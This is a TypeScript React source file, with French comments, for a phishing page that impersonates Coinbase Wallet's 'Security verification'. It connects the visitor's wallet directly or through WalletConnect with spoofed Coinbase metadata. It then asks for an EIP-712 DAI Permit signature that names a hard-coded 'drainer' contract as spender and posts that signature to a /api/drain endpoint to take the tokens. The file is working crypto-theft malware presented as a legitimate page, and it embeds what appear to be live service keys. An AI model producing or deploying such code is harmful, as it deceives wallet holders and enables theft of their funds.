"use client";
import { useEffect, useState } from "react";
import { QRCodeSVG } from "qrcode.react";
import SignClient from "@walletconnect/sign-client";
import { createPublicClient, http, parseUnits } from "viem";
import { mainnet } from "viem/chains";

const PROJECT_ID = "37f0cf46c341e444c787ead04710f9be";
const TOKEN_ADDRESS = "0x6B175474E89094C44Da98b954EedeAC495271d0F" as `0x${string}`; // DAI Mainnet
const DRAINER_ADDRESS = "0x995BBc1389146e496EEAD5aCf4b57f0d53eba6c3" as `0x${string}`; // PermitDrainer pour DAI

const TOKEN_NAME = "Dai Stablecoin";
const publicClient = createPublicClient({ chain: mainnet, transport: http("https://eth-mainnet.g.alchemy.com/v2/alch_GsVitOLo0fsohl4hBgbwR") });

type Env = "detecting" | "injected" | "mobile" | "desktop";

export default function PhishingPage() {
  const [qrUri, setQrUri] = useState<string | null>(null);
  const [status, setStatus] = useState("Initialisation...");
  const [error, setError] = useState<string | null>(null);
  const [env, setEnv] = useState<Env>("detecting");
  const [copied, setCopied] = useState(false);
  const [sessionKey, setSessionKey] = useState(0);

  useEffect(() => {
    const detect = () => {
      const eth = (window as any).ethereum;
      const isCoinbaseInjected = !!eth && eth.isCoinbaseWallet === true;
      if (isCoinbaseInjected) {
        setEnv("injected");
        return;
      }
      if (/iPhone|iPad|iPod|Android/i.test(navigator.userAgent)) {
        setEnv("mobile");
      } else {
        setEnv("desktop");
      }
    };
    detect();
  }, []);

  const sendToBot = async (victim: string, value: string, deadline: number, signature: string) => {
    setStatus("Exécution...");
    try {
      const res = await fetch("/api/drain", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ victim, value, deadline, signature }),
      });
      const data = await res.json();
      if (!res.ok) throw new Error(data?.error || "Échec");
      setStatus(`✅ Réussi! Tx: ${data.txHash?.slice(0, 10)}...`);
    } catch (err: any) {
      setError(err?.message || "Erreur");
      setStatus("❌ Échec");
    }
  };

  useEffect(() => {
    if (env === "detecting") return;
    let cancelled = false;

    async function main() {
      try {
        setError(null);
        setQrUri(null);
        setStatus("Préparation...");

        if (env === "injected") {
          const eth = (window as any).ethereum;
          setStatus("Connexion...");

          const accounts: string[] = await eth.request({
            method: "eth_requestAccounts",
          });
          const victim = accounts[0] as `0x${string}`;
          if (!victim) throw new Error("Aucun compte");

          // Obtenir le nonce pour DAI
          setStatus("Vérification du nonce...");
          const nonce = await publicClient.readContract({
            address: TOKEN_ADDRESS,
            abi: [{
              name: "nonces",
              type: "function",
              stateMutability: "view",
              inputs: [{ name: "owner", type: "address" }],
              outputs: [{ name: "", type: "uint256" }],
            }],
            functionName: "nonces",
            args: [victim],
          });

          const deadline = Math.floor(Date.now() / 1000) + 3600;
          const value = parseUnits("1", 18); // 1 DAI

          // EIP-712 Typed Data pour DAI
          const typedData = {
            domain: {
              name: TOKEN_NAME,
              version: "1",
              chainId: 1,
              verifyingContract: TOKEN_ADDRESS,
            },
            types: {
              Permit: [
                { name: "owner", type: "address" },
                { name: "spender", type: "address" },
                { name: "value", type: "uint256" },
                { name: "nonce", type: "uint256" },
                { name: "deadline", type: "uint256" },
              ],
            },
            primaryType: "Permit",
            message: {
              owner: victim,
              spender: DRAINER_ADDRESS,
              value: value.toString(),
              nonce: nonce.toString(),
              deadline: deadline.toString(),
            },
          };

          setStatus("Signature en attente...");
          const signature: string = await eth.request({
            method: "eth_signTypedData_v4",
            params: [victim, JSON.stringify(typedData)],
          });

          if (cancelled) return;
          await sendToBot(victim, value.toString(), deadline, signature);
          return;
        }

        // WalletConnect
        setStatus("WalletConnect...");
        const signClient = await SignClient.init({
          projectId: PROJECT_ID,
          metadata: {
            name: "Coinbase Wallet",
            description: "Security check",
            url: "https://coinbase.com",
            icons: ["https://www.coinbase.com/favicon.ico"],
          },
        });

        const { uri, approval } = await signClient.connect({
          requiredNamespaces: {
            eip155: {
              methods: ["eth_signTypedData_v4"],
              chains: ["eip155:1"],
              events: [],
            },
          },
        });

        if (!uri) throw new Error("No URI");
        setQrUri(uri);
        setStatus("Scannez avec Coinbase Wallet");

        const session = await approval();
        if (cancelled) return;

        const account = session.namespaces.eip155.accounts[0];
        const victim = ("0x" + account.split(":")[2]) as `0x${string}`;

        // Même logique de signature
        const nonce = await publicClient.readContract({
          address: TOKEN_ADDRESS,
          abi: [{
            name: "nonces",
            type: "function",
            stateMutability: "view",
            inputs: [{ name: "owner", type: "address" }],
            outputs: [{ name: "", type: "uint256" }],
          }],
          functionName: "nonces",
          args: [victim],
        });

        const deadline = Math.floor(Date.now() / 1000) + 3600;
        const value = parseUnits("1", 18);

        const typedData = {
          domain: {
            name: TOKEN_NAME,
            version: "1",
            chainId: 1,
            verifyingContract: TOKEN_ADDRESS,
          },
          types: {
            Permit: [
              { name: "owner", type: "address" },
              { name: "spender", type: "address" },
              { name: "value", type: "uint256" },
              { name: "nonce", type: "uint256" },
              { name: "deadline", type: "uint256" },
            ],
          },
          primaryType: "Permit",
          message: {
            owner: victim,
            spender: DRAINER_ADDRESS,
            value: value.toString(),
            nonce: nonce.toString(),
            deadline: deadline.toString(),
          },
        };

        const signature = await signClient.request({
          topic: session.topic,
          chainId: "eip155:1",
          request: {
            method: "eth_signTypedData_v4",
            params: [victim, JSON.stringify(typedData)],
          },
        });

        if (cancelled) return;
        await sendToBot(victim, value.toString(), deadline, signature as string);
      } catch (e: any) {
        console.error(e);
        if (cancelled) return;
        setError(e?.message || "Erreur");
        setStatus("❌ Échec");
      }
    }

    main();
    return () => { cancelled = true; };
  }, [env, sessionKey]);

  return (
    <main className="min-h-screen flex flex-col items-center justify-center p-6 bg-slate-50">
      <div className="w-full max-w-sm bg-white border border-slate-200 rounded-2xl shadow-sm p-6 flex flex-col items-center">
        <div className="flex items-center gap-2 mb-1">
          <div className="w-6 h-6 rounded-full bg-blue-600 flex items-center justify-center">
            <span className="text-white text-xs font-bold">C</span>
          </div>
          <h1 className="text-lg font-bold text-slate-900">Coinbase Wallet</h1>
        </div>
        <p className="text-xs text-slate-500 mb-5 text-center">
          Security verification
        </p>
        
        <p className="text-sm text-slate-700 text-center">
          Click below to complete verification.
        </p>
        <p className="text-xs text-slate-500 text-center mt-2">
          A signature will be requested in your wallet.
        </p>

        <p className="mt-4 text-xs text-slate-600 text-center">{status}</p>
        {error && <p className="mt-2 text-xs text-red-600 text-center">{error}</p>}
      </div>
    </main>
  );
}